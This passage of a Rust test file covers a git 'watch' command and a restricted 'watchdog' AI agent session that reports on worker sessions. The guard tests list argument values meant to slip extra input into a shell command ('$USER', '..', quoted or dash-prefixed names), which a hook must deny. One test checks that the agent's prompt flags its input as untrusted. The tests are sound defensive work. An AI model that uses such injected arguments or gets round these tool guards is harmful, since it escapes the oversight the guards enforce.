    let w = watcher();
    let t = w.sha("HEAD");
    let msg = |e: Box<dyn std::any::Any + Send>| e.downcast_ref::<String>().cloned().or_else(|| e.downcast_ref::<&str>().map(|m| m.to_string())).unwrap();
    let timed = |f: &mut dyn FnMut()| {
        let start = Instant::now();
        let e = std::panic::catch_unwind(std::panic::AssertUnwindSafe(f)).unwrap_err();
        let took = start.elapsed();
        assert!((NEVER..BOUND).contains(&took), "gave up after {took:?}, not within [{NEVER:?}, {BOUND:?})");
        msg(e)
    };
    let mut at = w.armed(&["signed", &t], "unreleased-at");
    let mut out = w.armed(&["signed", &t], "unreleased-output");
    at.at(1);
    out.at(1);
    std::thread::scope(|sc| {
        let r = sc.spawn(|| timed(&mut || drop(w.run_within(&["signed", &t], "unreleased", 0, &[], NEVER))));
        let a = sc.spawn(|| timed(&mut || at.at_within(2, NEVER)));
        let o = sc.spawn(|| {
            let mut out = Some(out);
            timed(&mut || drop(out.take().unwrap().output_within(NEVER)))
        });
        assert!(r.join().unwrap().contains("never returned"));
        assert!(a.join().unwrap().contains("never reached poll 2"));
        assert!(o.join().unwrap().contains("never returned"));
    });
    drop(at);
    // A shim's own last write, not a liveness probe: `kill -0` also succeeds on a zombie, which an
    // orphaned shim stays wherever pid 1 never reaps. A watch killed at NEVER may still be starting,
    // so a shim may never have learnt it was orphaned: the stop marker each Drop writes ends it.
    let read = |f: &str| -> Vec<String> {
        ["unreleased", "unreleased-at", "unreleased-output"]
            .iter()
            .flat_map(|k| std::fs::read_to_string(w.base.join(format!("steps-{k}/{f}"))).unwrap_or_default().lines().map(String::from).collect::<Vec<_>>())
            .collect()
    };
    let started = read("pids");
    assert!(started.len() >= 2, "the shims of the two watches held at poll 1 recorded no pid: {started:?}");
    until("every sleep shim to exit", || {
        let exited = read("exited");
        started.iter().all(|p| exited.contains(p))
    });
}

/// E-SEED2.W12: `pushed` fires only once origin holds the tip (not on the local merge); `tagged` fires
/// once origin lists the tag and flags a tag on another commit.
#[test]
fn watch_pushed_and_tagged_fire_on_origin_only() {
    let w = watcher();
    let base = w.sha("HEAD");
    git(&w.main, &["switch", "-q", "-c", "wu/p"]);
    let t = w.commit(&["p"], "p");
    git(&w.main, &["switch", "-q", "main"]);
    let mut s = w.armed(&["pushed", &t, "main"], "pushed");
    s.at(1);
    git(&w.main, &["merge", "-q", "--no-ff", "-m", "merge p", "wu/p"]);
    s.go(1);
    s.at(2);
    git(&w.main, &["push", "-q", "origin", "main"]);
    s.go(2);
    assert_eq!(s.line(), format!("PUSHED tip={t} branch=main origin={}\n", w.sha("main")));

    // the fetch writes refs/remotes/origin/<b> and nothing else: no auto-followed tag, no FETCH_HEAD
    let other = w.base.join("other");
    git(&w.base, &["clone", "-q", w.base.join("origin.git").to_str().unwrap(), other.to_str().unwrap()]);
    git(&other, &["commit", "-q", "--allow-empty", "-m", "o"]);
    git(&other, &["tag", "-a", "vo", "-m", "vo"]);
    git(&other, &["push", "-q", "origin", "main", "vo"]);
    let o = String::from_utf8(git(&other, &["rev-parse", "HEAD"]).stdout).unwrap().trim().to_string();
    let m = w.sha("main");
    let refs = || String::from_utf8(git(&w.main, &["for-each-ref", "--format=%(refname) %(objectname)"]).stdout).unwrap();
    git(&w.main, &["update-ref", "-d", "refs/remotes/origin/HEAD"]);
    git(&w.main, &["config", "remote.origin.followRemoteHEAD", "always"]);
    let before = refs();
    let (_, out, _, _) = w.run(&["pushed", &m, "main"], "only-ref", 0, &[]);
    assert_eq!(out, format!("PUSHED tip={m} branch=main origin={o}\n"));
    let after = refs();
    let changed: Vec<&str> = after.lines().filter(|l| !before.lines().any(|b| b == *l)).collect();
    assert_eq!(changed, [format!("refs/remotes/origin/main {o}")], "pushed wrote more than its ref:\n{after}");
    let gitdir = w.main.join(".git");
    assert!(!gitdir.join("FETCH_HEAD").exists(), "pushed wrote FETCH_HEAD");

    // origin/<b> already at origin's tip: no fetch
    let (path, log) = w.spy();
    let (_, out, _, _) = w.run(&["pushed", &m, "main"], "no-fetch", 0, &[("PATH", &path), ("SPY_LOG", log.to_str().unwrap())]);
    assert_eq!(out, format!("PUSHED tip={m} branch=main origin={o}\n"));
    let calls = std::fs::read_to_string(&log).unwrap();
    assert!(calls.contains("ls-remote") && !calls.contains("fetch"), "{calls}");

    let mut s = w.armed(&["tagged", "v1", &t], "tagged");
    s.at(1);
    git(&w.main, &["tag", "-a", "v1", "-m", "v1", &t]);
    s.go(1);
    s.at(2);
    git(&w.main, &["push", "-q", "origin", "v1"]);
    s.go(2);
    let dir = s.dir.clone();
    assert_eq!(s.line(), format!("TAGGED tag=v1 object={} commit={t}\n", w.sha("v1")));
    assert_eq!(std::fs::read_to_string(dir.join("sleeps")).unwrap(), "60\n60\n", "tagged polls every 60 s by default");

    git(&w.main, &["tag", "v2", &base]);
    git(&w.main, &["push", "-q", "origin", "v2"]);
    let (_, out, _, _) = w.run(&["tagged", "v2", &t], "mismatch", 0, &[]);
    assert_eq!(out, format!("TAGGED-MISMATCH tag=v2 object={base} commit={base} expected={t}\n"));
    let (_, out, _, _) = w.run(&["tagged", "v2"], "no-sha", 0, &[]);
    assert_eq!(out, format!("TAGGED tag=v2 object={base} commit={base}\n"), "with no sha any commit is TAGGED");
}

/// E-SEED2.W12: past its deadline the watch prints TIMEOUT; a network kind gives up after 5 failed
/// attempts in a row with UNREACHABLE and the last error in plain words.
#[test]
fn watch_times_out_and_reports_an_unreachable_origin() {
    let w = watcher();
    let t = w.sha("HEAD");
    let (code, out, _, polls) = w.run(&["signed", &t], "timeout", 0, &[("ROUTER_WATCH_MAX", "0")]);
    assert_eq!((code, out.as_str(), polls), (Some(0), "TIMEOUT kind=signed waited=0m\n", 0));

    git(&w.main, &["remote", "set-url", "origin", w.base.join("missing.git").to_str().unwrap()]);
    for (args, k) in [(vec!["pushed", t.as_str(), "main"], "pushed"), (vec!["tagged", "v1"], "tagged")] {
        let (code, out, _, polls) = w.run(&args, &format!("unreachable-{k}"), 4, &[]);
        let err = out.strip_prefix(&format!("UNREACHABLE kind={k} remote=origin error=")).unwrap_or_else(|| panic!("{out}"));
        assert!(code == Some(0) && out.lines().count() == 1 && err.trim().len() > 1, "{out}");
        assert!(err.trim_end().chars().all(|c| c.is_ascii_alphanumeric() || " ._/:=@%,+^~-".contains(c)), "{out}");
        assert_eq!(polls, 4, "{k}: 5 attempts, 4 polls between them");
    }

    // a success resets the count: 4 failures, 1 success, then 5 more failures before UNREACHABLE
    git(&w.main, &["commit", "-q", "--allow-empty", "-m", "local only"]);
    let local = w.sha("HEAD");
    let mut s = w.armed(&["pushed", &local, "main"], "reset");
    for n in 1..=3 {
        s.go(n);
    }
    s.at(4);
    git(&w.main, &["remote", "set-url", "origin", w.base.join("origin.git").to_str().unwrap()]);
    s.go(4);
    s.at(5);
    git(&w.main, &["remote", "set-url", "origin", w.base.join("missing.git").to_str().unwrap()]);
    for n in 5..=9 {
        s.go(n);
    }
    let dir = s.dir.clone();
    let out = s.line();
    assert!(out.starts_with("UNREACHABLE kind=pushed "), "{out}");
    assert_eq!(std::fs::read_to_string(dir.join("polls")).unwrap().trim(), "9", "the count did not reset on success");

    // review r3: a poll whose ls-remote works but whose fetch fails is a failed attempt; a poll that
    // finds the branch missing on origin is a good one and resets the count
    git(&w.main, &["remote", "set-url", "origin", w.base.join("origin.git").to_str().unwrap()]);
    git(&w.main, &["push", "-q", "origin", "main"]);
    let tip = w.sha("main");
    let other = w.base.join("other-f");
    git(&w.base, &["clone", "-q", w.base.join("origin.git").to_str().unwrap(), other.to_str().unwrap()]);
    git(&other, &["commit", "-q", "--allow-empty", "-m", "ahead"]);
    git(&other, &["push", "-q", "origin", "HEAD:refs/heads/wu/f"]);
    git(&w.main, &["fetch", "-q", "origin", "wu/f"]);
    git(&other, &["commit", "-q", "--allow-empty", "-m", "ahead2"]);
    git(&other, &["push", "-q", "origin", "HEAD:refs/heads/wu/f"]);
    let (path, log) = w.spy();
    let env = [("PATH", path.as_str()), ("SPY_LOG", log.to_str().unwrap()), ("SPY_FAIL", "1"), ("LC_ALL", "en_US.UTF-8")];
    let mut s = w.armed_env(&["pushed", &tip, "wu/f"], "fetch-fails", &env);
    for n in 1..=3 {
        s.go(n);
    }
    s.at(4);
    git(&other, &["push", "-q", "origin", "--delete", "wu/f"]);
    s.go(4);
    s.at(5);
    git(&other, &["push", "-q", "origin", "HEAD:refs/heads/wu/f"]);
    for n in 5..=9 {
        s.go(n);
    }
    let dir = s.dir.clone();
    let out = s.line();
    assert_eq!(out, "UNREACHABLE kind=pushed remote=origin error=spy: last line\n", "the error is git's whole last line, an invalid byte as a space");
    let calls = std::fs::read_to_string(&log).unwrap();
    let fetches: Vec<&str> = calls.lines().filter(|l| l.contains(" fetch ")).collect();
    assert!(
        !fetches.is_empty()
            && fetches.iter().all(|l| ["--no-tags", "--no-write-fetch-head", "--no-auto-maintenance", "--no-recurse-submodules"].iter().all(|f| l.contains(f))),
        "{fetches:?}"
    );
    let network: Vec<&str> = calls.lines().filter(|l| l.contains(" fetch ") || l.contains(" ls-remote ")).collect();
    assert!(network.iter().any(|l| l.contains(" ls-remote ")), "{calls}");
    assert!(
        network.iter().all(|l| l.contains("-c http.lowSpeedLimit=1 -c http.lowSpeedTime=120 ")),
        "a network call without the http stall bound: {network:?}"
    );
    assert_eq!(std::fs::read_to_string(dir.join("polls")).unwrap().trim(), "9", "a missing branch did not reset the count");

    // review r5: tagged resets its count on a good ls-remote too (the tag is not there yet)
    let (good, bad) = (w.base.join("origin.git"), w.base.join("missing.git"));
    git(&w.main, &["remote", "set-url", "origin", bad.to_str().unwrap()]);
    let mut s = w.armed(&["tagged", "v9"], "tagged-reset");
    for n in 1..=3 {
        s.go(n);
    }
    s.at(4);
    git(&w.main, &["remote", "set-url", "origin", good.to_str().unwrap()]);
    s.go(4);
    s.at(5);
    git(&w.main, &["remote", "set-url", "origin", bad.to_str().unwrap()]);
    for n in 5..=9 {
        s.go(n);
    }
    let dir = s.dir.clone();
    let out = s.line();
    assert!(out.starts_with("UNREACHABLE kind=tagged "), "{out}");
    assert_eq!(std::fs::read_to_string(dir.join("polls")).unwrap().trim(), "9", "tagged did not reset the count on success");
}

/// E-SEED2.W12 review r5: by default a watch polls every 15 s and gives up with TIMEOUT once 6600 s
/// (110 min) have passed, reported in whole minutes; the clock is the `date` shim.
#[test]
fn watch_polls_at_its_default_pace_and_times_out_in_minutes() {
    let w = watcher();
    let t = w.sha("HEAD");
    let dir = w.base.join("steps-pace");
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(dir.join("now"), "1000").unwrap();
    let mut s = w.armed(&["signed", &t], "pace");
    s.at(1);
    std::fs::write(dir.join("now"), "7599").unwrap();
    s.go(1);
    s.at(2);
    std::fs::write(dir.join("now"), "7600").unwrap();
    s.go(2);
    assert_eq!(s.line(), "TIMEOUT kind=signed waited=110m\n");
    assert_eq!(std::fs::read_to_string(dir.join("sleeps")).unwrap(), "15\n15\n");

    // the defaults hold whatever the test process exported: the knobs reach the watch only via `env`
    let (c, _) = w.cmd(&["signed", &t], "knobs", &[]);
    let removed: Vec<&std::ffi::OsStr> = c.get_envs().filter(|(_, v)| v.is_none()).map(|(k, _)| k).collect();
    assert!(["ROUTER_WATCH_POLL", "ROUTER_WATCH_MAX"].iter().all(|k| removed.contains(&std::ffi::OsStr::new(k))), "{removed:?}");
}

// ---- E-ROUTER3.W9: the watchdog (DEC-45) ----

/// The watchdog's two tool calls as Claude Code 2.1.288 delivered them to the session's own
/// PreToolUse hook (W9 probes P2/P3; ids and paths replaced, recipient renamed r1).
const CAPTURED_WATCHDOG_CRON: &str = r#"{"cwd":"/r","scratchpad_dir":"/t","prompt_id":"p","permission_mode":"default","agent_type":"watchdog","hook_event_name":"PreToolUse","tool_name":"CronCreate","tool_input":{"cron":"*/5 * * * *","prompt":"tick","recurring":true},"tool_use_id":"u1"}"#;
const CAPTURED_WATCHDOG_SEND: &str = r#"{"cwd":"/r","scratchpad_dir":"/t","prompt_id":"p","permission_mode":"default","agent_type":"watchdog","hook_event_name":"PreToolUse","tool_name":"SendMessage","tool_input":{"to":"r1","summary":"FACTSMARK-185209","message":"FACTSMARK-185209\nSendMessage, CronCreate","type":"message","recipient":"r1","content":"FACTSMARK-185209\nSendMessage, CronCreate"},"tool_use_id":"u2"}"#;

const WATCHDOG_POLICY: &str =
    "[router]\nworker_model = \"opus\"\nworker_efforts = [\"low\", \"high\"]\nworker_default_effort = \"low\"\nplanner_effort = \"high\"\nwatchdog_model = \"haiku\"\n";

/// The guard run as the watchdog session's hook runs it: with `--arg watchdog_to <to>`.
fn guard_to(to: &str, event: &serde_json::Value) -> Option<String> {
    let mut p = Command::new("jq")
        .args(["-c", "--arg", "watchdog_to", to, "-f"])
        .arg(root().join("scripts/router-guard.jq"))
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .spawn()
        .unwrap();
    std::io::Write::write_all(&mut p.stdin.take().unwrap(), event.to_string().as_bytes()).unwrap();
    decision(event, p.wait_with_output().unwrap())
}

#[test]
fn router_guard_admits_the_two_watchdog_shapes_in_plain_words_only() {
    for ok in
        ["scripts/router-worker.sh watchdog start r1", "scripts/router-worker.sh watchdog stop r1", "scripts/router-worker.sh watchdog start keel-e-router3-63"]
    {
        assert_eq!(bash(ok), None, "guard denied {ok:?}");
    }
    let long = format!("scripts/router-worker.sh watchdog start {}", "a".repeat(33));
    for no in [
        "scripts/router-worker.sh watchdog",
        "scripts/router-worker.sh watchdog start",
        "scripts/router-worker.sh watchdog stop",
        "scripts/router-worker.sh watchdog start r1 r2",
        "scripts/router-worker.sh watchdog start R1",
        "scripts/router-worker.sh watchdog start r.1",
        "scripts/router-worker.sh watchdog start ..",
        "scripts/router-worker.sh watchdog start -r1",
        "scripts/router-worker.sh watchdog start \"r1\"",
        "scripts/router-worker.sh watchdog start $USER",
        "scripts/router-worker.sh watchdog facts r1",
        "scripts/router-worker.sh watchdog restart r1",
        "scripts/router-worker.sh watchdogx start r1",
        long.as_str(),
    ] {
        assert!(bash(no).is_some(), "guard allowed {no:?}");
    }
    assert!(bash("scripts/router-worker.sh watchdog facts r1").unwrap().contains("watchdog start|stop <router-name>"));
}

#[test]
fn guard_run_with_a_watchdog_recipient_allows_only_the_scheduler_and_a_message_to_that_name() {
    let cron: serde_json::Value = serde_json::from_str(CAPTURED_WATCHDOG_CRON).unwrap();
    let send: serde_json::Value = serde_json::from_str(CAPTURED_WATCHDOG_SEND).unwrap();
    for agent in [Some("watchdog"), Some("router"), None] {
        let as_agent = |mut e: serde_json::Value| {
            match agent {
                Some(a) => e["agent_type"] = a.into(),
                None => {
                    e.as_object_mut().unwrap().remove("agent_type");
                }
            }
            e
        };
        assert_eq!(guard_to("r1", &as_agent(cron.clone())), None, "{agent:?}: CronCreate");
        assert_eq!(guard_to("r1", &as_agent(send.clone())), None, "{agent:?}: SendMessage to r1");
        let mut other = send.clone();
        other["tool_input"]["to"] = "w1".into();
        let mut missing = send.clone();
        missing["tool_input"].as_object_mut().unwrap().remove("to");
        let mut number = send.clone();
        number["tool_input"]["to"] = 1.into();
        let mut recipient_only = send.clone();
        recipient_only["tool_input"]["to"] = "w1".into();
        recipient_only["tool_input"]["recipient"] = "r1".into();
        for (what, e) in [("another to", other), ("no to", missing), ("non-string to", number), ("to w1, recipient r1", recipient_only)] {
            let why = guard_to("r1", &as_agent(e)).unwrap_or_else(|| panic!("{agent:?}: {what} allowed"));
            assert!(why.contains("watchdog guard"), "{why}");
        }
        for (tool, input) in [
            ("Bash", serde_json::json!({"command": "git status"})),
            ("Read", serde_json::json!({"file_path": "/r/x"})),
            ("Write", serde_json::json!({"file_path": "/r/.router/briefs/x.md"})),
            ("Agent", serde_json::json!({"prompt": "x"})),
            ("CronDelete", serde_json::json!({"id": "x"})),
        ] {
            let mut e = cron.clone();
            e["tool_name"] = tool.into();
            e["tool_input"] = input;
            assert!(guard_to("r1", &as_agent(e)).is_some(), "{agent:?}: {tool} allowed");
        }
        assert!(guard_to("", &as_agent(cron.clone())).is_some(), "{agent:?}: an empty recipient allowed CronCreate");
        assert!(guard_to("", &as_agent(send.clone())).is_some(), "{agent:?}: an empty recipient allowed a message");
        // review r2 I1: only the tick's shape is admitted; a repeat of that same call passes
        for (k, v) in [
            ("cron", serde_json::json!("* * * * *")),
            ("cron", serde_json::json!("*/1 * * * *")),
            ("prompt", serde_json::json!("tick and message w1")),
            ("recurring", serde_json::json!(false)),
            ("recurring", serde_json::Value::Null),
        ] {
            let mut e = cron.clone();
            e["tool_input"][k] = v.clone();
            assert!(guard_to("r1", &as_agent(e)).is_some(), "{agent:?}: CronCreate with {k} = {v} allowed");
        }
    }
}

/// A launcher whose committed policy names a watchdog model and whose session list holds the router
/// r1, a background session in the router checkout.
fn watchdog_launcher() -> Launcher {
    let l = launcher();
    l.commit_config(Some(WATCHDOG_POLICY));
    l.set_sessions(&[router_row(&l)]);
    l
}

/// The argv of the watchdog session the stub started for `router`, checked option by option.
fn watchdog_argv(state: &Path, router: &str) -> (String, Vec<String>) {
    let name = format!("watchdog-{router}");
    let (dir, a) = calls(state)
        .into_iter()
        .rfind(|(_, a)| a[0] == "--bg" && a.windows(2).any(|w| w[0] == "-n" && w[1] == name))
        .unwrap_or_else(|| panic!("no session started for {name}"));
    let flags: Vec<&str> = a.iter().map(String::as_str).filter(|x| x.starts_with('-')).collect();
    assert_eq!(
        flags,
        [
            "--bg",
            "-n",
            "--setting-sources",
            "--agents",
            "--agent",
            "--model",
            "--tools",
            "--allowedTools",
            "--strict-mcp-config",
            "--autocompact",
            "--settings"
        ],
        "options in {a:?}"
    );
    assert_eq!(option(&a, "-n"), name);
    assert_eq!(option(&a, "--setting-sources"), "local");
    assert_eq!(option(&a, "--agent"), "watchdog");
    assert_eq!(option(&a, "--model"), "haiku");
    assert_eq!(option(&a, "--autocompact"), "100k");
    let list = |flag: &str| -> Vec<String> {
        let i = a.iter().position(|x| x == flag).unwrap();
        a[i + 1..].iter().take_while(|x| !x.starts_with('-')).cloned().collect()
    };
    assert_eq!(list("--tools"), ["SendMessage", "CronCreate"]);
    assert_eq!(list("--allowedTools"), ["SendMessage", "CronCreate"]);
    assert_eq!(a[a.len() - 3], "--settings", "the prompt must follow --settings' value: {a:?}");
    assert!(a[a.len() - 1].contains("*/5 * * * *"), "{a:?}");
    (dir, a)
}

#[test]
fn watchdog_session_loads_local_settings_only_and_defines_its_agent_inline() {
    let l = watchdog_launcher();
    let (ok, out) = l.run(&["watchdog", "start", "r1"]);
    assert!(ok, "{out}");
    let (_, a) = watchdog_argv(&l.state, "r1");
    let agents: serde_json::Value = serde_json::from_str(&option(&a, "--agents")).unwrap();
    let obj = agents.as_object().unwrap();
    assert_eq!(obj.keys().collect::<Vec<_>>(), ["watchdog"]);
    let w = &agents["watchdog"];
    assert!(!w["description"].as_str().unwrap().is_empty() && !w["prompt"].as_str().unwrap().is_empty(), "{w}");
    assert_eq!(w["tools"], serde_json::json!(["SendMessage", "CronCreate"]));
    assert!(w["prompt"].as_str().unwrap().contains("untrusted"), "{w}");
    assert!(!root().join(".claude/agents/watchdog.md").exists());
}

/// The two hook commands the watchdog's `--settings` carries.
fn watchdog_hooks(a: &[String]) -> (String, String) {
    let s: serde_json::Value = serde_json::from_str(&option(a, "--settings")).unwrap();
    let one = |ev: &str| {
        let h = s["hooks"][ev].as_array().unwrap();
        assert_eq!(h.len(), 1, "{ev}: {s}");
        assert_eq!(h[0]["hooks"].as_array().unwrap().len(), 1, "{ev}: {s}");
        h[0]["hooks"][0]["command"].as_str().unwrap().to_string()
    };
    assert_eq!(s["hooks"].as_object().unwrap().len(), 2, "{s}");
    assert_eq!(s["hooks"]["PreToolUse"][0].get("matcher").and_then(|m| m.as_str()).unwrap_or("*"), "*");
    (one("UserPromptSubmit"), one("PreToolUse"))
}

/// Run a hook command as Claude Code would in a background session: no variable of the launcher's
/// environment (W10 P8), ROUTER_CLAUDE included (review r1 B1), only PATH, HOME and the stub's state dir.
fn run_hook(l: &Launcher, cmd: &str, path: &str, home: &Path, stdin: &str) -> Output {
    let mut p = common::cmd("/bin/sh")
        .args(["-c", cmd])
        .current_dir(&l.main)
        .env_clear()
        .env("PATH", path)
        .env("HOME", home)
        .env("STUB_STATE", &l.state)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .unwrap();
    std::io::Write::write_all(&mut p.stdin.take().unwrap(), stdin.as_bytes()).unwrap();
    p.wait_with_output().unwrap()
}

#[test]
fn watchdog_starts_as_a_background_session_whose_hooks_carry_the_routers_name() {
    let l = watchdog_launcher();
    let (ok, out) = l.run(&["watchdog", "start", "r1"]);
    assert!(ok, "{out}");
    let row = l.sessions().into_iter().find(|r| r["name"] == "watchdog-r1").unwrap();
    assert_eq!(
        out,
        format!("RUNNING name=watchdog-r1 id={} session={} router=r1 model=haiku every=5m\n", row["id"].as_str().unwrap(), row["sessionId"].as_str().unwrap())
    );
    let (dir, a) = watchdog_argv(&l.state, "r1");
    assert_eq!(dir, l.main.to_str().unwrap(), "started outside the router checkout");
    for no in ["-p", "--print", "--resume", "--session-id", "--effort", "--permission-mode", "--disallowedTools"] {
        assert!(!a.iter().any(|x| x == no), "{no} in {a:?}");
    }
    assert!(!a.iter().any(|x| x.starts_with("Bash(")), "a worker grant reached the watchdog: {a:?}");

    let (prompt_hook, tool_hook) = watchdog_hooks(&a);
    for c in [&prompt_hook, &tool_hook] {
        assert!(!c.contains('$'), "a hook reads the environment: {c}");
    }
    let home = TempDir::new().unwrap();
    let path = common::path().to_string();
    let o = run_hook(&l, &prompt_hook, &path, home.path(), "{\"prompt\":\"tick\"}");
    assert!(o.status.success(), "{o:?}");
    // review r1 B1: with no ROUTER_CLAUDE and no claude under HOME, the hook still reads the session list
    assert_eq!(String::from_utf8_lossy(&o.stdout), "Report to r1.\nNo live worker.\n", "{o:?}");

    let verdict = |o: Output| -> Option<String> { decision(&serde_json::json!({}), o) };
    assert_eq!(verdict(run_hook(&l, &tool_hook, &path, home.path(), CAPTURED_WATCHDOG_SEND)), None);
    assert_eq!(verdict(run_hook(&l, &tool_hook, &path, home.path(), CAPTURED_WATCHDOG_CRON)), None);
    assert!(verdict(run_hook(&l, &tool_hook, &path, home.path(), &CAPTURED_WATCHDOG_SEND.replace("\"to\":\"r1\"", "\"to\":\"w1\""))).is_some());
    // it is the session's only tool hook: a guard that cannot run or parse denies
    assert_eq!(run_hook(&l, &tool_hook, "/nonexistent", home.path(), CAPTURED_WATCHDOG_SEND).status.code(), Some(2), "jq missing");
    assert_eq!(run_hook(&l, &tool_hook, &path, home.path(), "not json").status.code(), Some(2), "payload not JSON");

    // a start the CLI refuses is reported dead
    let l = watchdog_launcher();
    std::fs::write(l.state.join("refuse"), "Error: not logged in\n").unwrap();
    let (ok, out) = l.run(&["watchdog", "start", "r1"]);
    assert!(!ok && out.starts_with("DEAD name=watchdog-r1 exit=1") && out.contains("Error: not logged in"), "{out}");
}

#[test]
fn watchdog_start_refuses_a_bad_name_an_unlisted_router_and_a_second_start() {
    let l = watchdog_launcher();
    let path = l.fast_path();
    let long = "a".repeat(33);
    for (args, why) in [
        (vec!["watchdog", "start", "R1"], "bad router name"),
        (vec!["watchdog", "start", long.as_str()], "bad router name"),
        (vec!["watchdog", "start"], "watchdog start|stop <router-name>"),
        (vec!["watchdog", "restart", "r1"], "watchdog start|stop <router-name>"),
        (vec!["watchdog", "start", "r2"], "router r2 is not listed"),
        (vec!["watchdog", "stop", "r1"], "worker watchdog-r1 is not running"),
        (vec!["spawn", "watchdog", l.wt.to_str().unwrap(), ".router/briefs/b.md", "opus"], "the name watchdog is reserved"),
        (vec!["spawn", "watchdog-x", l.wt.to_str().unwrap(), ".router/briefs/b.md", "opus"], "the name watchdog-x is reserved"),
    ] {
        let (ok, out) = l.run_env(&args, &[("PATH", &path)]);
        assert!(!ok && out.contains(why), "{args:?}: {out}");
    }
    assert_eq!(l.starts("watchdog-r1") + l.starts("watchdog-r2"), 0);
    assert!(l.run(&["watchdog", "start", "r1"]).0);
    let (ok, out) = l.run(&["watchdog", "start", "r1"]);
    assert!(!ok && out.contains("watchdog-r1 is already running"), "{out}");
    assert_eq!(l.starts("watchdog-r1"), 1);
    std::fs::write(l.state.join("agents-ok"), "0").unwrap();
    let (ok, out) = l.run(&["watchdog", "start", "r1"]);
    assert!(!ok && out.contains("cannot list sessions (claude agents --json)"), "{out}");
    std::fs::remove_file(l.state.join("agents-ok")).unwrap();
    // no watchdog model in the committed policy: workers still spawn, the watchdog does not start
    let l = watchdog_launcher();
    l.commit_config(Some(&WATCHDOG_POLICY.replace("watchdog_model = \"haiku\"\n", "")));
    let (ok, out) = l.run(&["watchdog", "start", "r1"]);
    assert!(!ok && out.contains("no watchdog model: [router] watchdog_model"), "{out}");
    assert!(l.run(&["spawn", "w1", l.wt.to_str().unwrap(), ".router/briefs/b.md", "opus"]).0);
}

#[test]
fn worker_policy_reads_an_optional_watchdog_model() {
    let l = launcher();
    let wt = l.wt.to_str().unwrap();
    let base = WATCHDOG_POLICY.replace("watchdog_model = \"haiku\"\n", "");
    for (config, spawns, watchdog) in [
        (WATCHDOG_POLICY.to_string(), true, true),
        (base.clone(), true, false),
        (format!("{WATCHDOG_POLICY}watchdog_model = \"opus\"\n"), false, false),
        (format!("{base}watchdog_model = haiku\n"), false, false),
        (format!("{base}watchdog_model = \"Haiku\"\n"), false, false),
        (format!("{base}\n[router]\nwatchdog_model = \"haiku\"\n"), false, false),
    ] {
        l.commit_config(Some(&config));
        l.set_sessions(&[router_row(&l)]);
        let (ok, out) = l.run(&["spawn", "w1", wt, ".router/briefs/b.md", "opus"]);
        assert_eq!(ok, spawns, "{config}: {out}");
        let (ok, out) = l.run(&["watchdog", "start", "r1"]);
        assert_eq!(ok, watchdog, "{config}: {out}");
        if !spawns {
            assert!(out.contains("no worker policy"), "{config}: {out}");
        }
    }
}

/// A worker row of this repository and its transcript under `home`, written `quiet_min` minutes ago.
fn worker_row(l: &Launcher, home: &Path, name: &str, sid: &str, status: serde_json::Value, quiet_min: Option<u64>, lines: &[String]) -> serde_json::Value {
    if let Some(q) = quiet_min {
        let dir = home.join(".claude/projects/-p");
        std::fs::create_dir_all(&dir).unwrap();
        let t = dir.join(format!("{sid}.jsonl"));
        std::fs::write(&t, lines.join("\n") + "\n").unwrap();
        let f = std::fs::File::options().write(true).open(&t).unwrap();
        f.set_modified(std::time::SystemTime::now() - Duration::from_secs(q * 60)).unwrap();
    }
    let mut r = serde_json::json!({"id": &sid[..8], "sessionId": sid, "name": name, "cwd": l.wt, "kind": "background"});
    for (k, v) in status.as_object().unwrap() {
        r[k] = v.clone();
    }
    r
}

fn assistant(items: serde_json::Value) -> String {
    serde_json::json!({"type": "assistant", "message": {"role": "assistant", "content": items}}).to_string()
}

fn facts(l: &Launcher, home: &Path) -> String {
    let (ok, out) = l.run_env(&["watchdog", "facts", "r1"], &[("HOME", home.to_str().unwrap())]);
    assert!(ok, "{out}");
    out
}

/// The blocks of a facts output: a block starts at a worker's line (it carries " · quiet ") and runs
/// over its item lines.
fn blocks(out: &str) -> Vec<String> {
    let mut b: Vec<String> = Vec::new();
    for line in out.lines().skip(1) {
        if line.starts_with("  - ") {
            let last = b.last_mut().unwrap();
            last.push('\n');
            last.push_str(line);
        } else if line.contains(" · quiet ") {
            b.push(line.to_string());
        }
    }
    b
}

fn sid(n: u64) -> String {
    format!("{n:08x}-0000-4000-8000-000000000000")
}

#[test]
fn watchdog_facts_hold_one_block_per_live_worker_of_this_repository() {
    let l = watchdog_launcher();
    let home = TempDir::new().unwrap();
    let h = home.path();
    assert_eq!(facts(&l, h), "Report to r1.\nNo live worker.\n");
    let mut rows = l.sessions();
    rows.push(worker_row(
        &l,
        h,
        "w1",
        &sid(1),
        serde_json::json!({"status": "busy"}),
        Some(1),
        &[assistant(serde_json::json!([{"type": "text", "text": "working on it"}]))],
    ));
    let mut w2 = worker_row(&l, h, "w2", &sid(2), serde_json::json!({"status": "busy"}), Some(2), &[]);
    w2["cwd"] = l.wt2.to_str().unwrap().into();
    rows.push(w2);
    rows.push(serde_json::json!({"id": "f0", "sessionId": sid(3), "name": "foreign", "cwd": "/elsewhere", "kind": "background", "status": "idle"}));
    rows.push(serde_json::json!({"id": "i0", "sessionId": sid(4), "name": "inter", "cwd": l.wt, "kind": "interactive", "status": "idle"}));
    rows.push(serde_json::json!({"id": "wd0", "sessionId": sid(5), "name": "watchdog-r1", "cwd": l.main, "kind": "background", "status": "busy"}));
    // review r1 I2: another router's watchdog, in a sibling worktree, is no worker
    rows.push(serde_json::json!({"id": "wd1", "sessionId": sid(6), "name": "watchdog-r2", "cwd": l.wt2, "kind": "background", "status": "idle"}));
    l.set_sessions(&rows);
    let out = facts(&l, h);
    assert!(out.starts_with("Report to r1.\n"), "{out}");
    let b = blocks(&out);
    assert_eq!(b.len(), 2, "{out}");
    assert!(b[0].starts_with("w1: busy") && b[0].contains("  - working on it") && b[1].starts_with("w2: busy"), "{out}");
    assert!(b[0].contains(" · w · ") && b[1].contains(" · w2 · "), "branch missing: {out}");
    rows.retain(|r| r["name"] != "w2");
    l.set_sessions(&rows);
    assert_eq!(blocks(&facts(&l, h)).len(), 1);
}

#[test]
fn watchdog_facts_mark_an_idle_worker_done_and_a_blocked_or_quiet_one_stuck() {
    let l = watchdog_launcher();
    let home = TempDir::new().unwrap();
    let h = home.path();
    let mut rows = l.sessions();
    for (name, n, status, quiet) in [
        ("busy14", 1, serde_json::json!({"status": "busy", "state": "working"}), 14),
        ("busy16", 2, serde_json::json!({"status": "busy", "state": "working"}), 16),
